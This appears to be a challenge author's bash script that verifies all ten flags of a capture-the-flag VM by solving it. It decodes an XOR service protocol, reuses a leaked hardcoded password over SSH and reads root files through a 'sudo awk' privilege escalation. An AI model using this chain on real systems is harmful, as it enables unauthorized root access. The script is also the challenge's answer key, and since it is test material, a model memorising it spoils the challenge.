#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, so any
# NAT/port quirks of this particular qemu test rig never matter --
# what's tested is the same thing a real player would reach once this
# is exported and imported with real (bridged/host-only) networking.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2212
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
SVC_PASSWORD="Fathom-Veil-9!"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'ironveil-noob-fieldlink:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flags 1,3,4,5: FieldLink protocol, decoded with the recovered XOR key (guest loopback via python3) =="
PROTO_OUT=$(SSH "python3 - <<'PYEOF'
import socket
def xf(s, key=0x5a):
    return bytes(b ^ key for b in s.encode())
def recv_all(sock, timeout=1.0):
    sock.settimeout(timeout)
    data=b''
    try:
        while True:
            c=sock.recv(4096)
            if not c: break
            data+=c
    except socket.timeout:
        pass
    return data
s=socket.create_connection(('127.0.0.1',7421))
print(recv_all(s).decode(errors='replace'))
for cmd in ['VERSION','STATUS','CONFIG']:
    s.sendall(xf(cmd)+b'\n')
    resp=recv_all(s)
    print(bytes(b^0x5a for b in resp).decode(errors='replace'))
PYEOF
")
F1=$(echo "$PROTO_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 1p)
F3=$(echo "$PROTO_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 2p)
F4=$(echo "$PROTO_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 3p)
F5=$(echo "$PROTO_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 4p)
check 1 "$F1"
check 3 "$F3"
check 4 "$F4"
check 5 "$F5"

echo "== Flag 2: strings on the compiled binary, no protocol interaction needed =="
F2=$(SSH "strings /opt/fieldlinkd" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"

echo "== Flag 6-7: SSH foothold with the credential leaked by CONFIG =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F6=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_fieldlink@localhost cat user.txt")
check 6 "$F6"
F7=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_fieldlink@localhost cat notes.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"

echo "== Flag 8: root-only log, read via the 'awk' GTFOBins escape =="
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_fieldlink@localhost 'sudo awk 1 /var/log/fieldlink_ops.log'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"

echo "== Flag 9-10: the same 'awk' escape, reading root's own files =="
ROOT_OUT=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_fieldlink@localhost 'sudo awk 1 /root/audit_notes.txt /root/root.txt'")
F9=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 1p)
F10=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 2p)
check 9 "$F9"
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
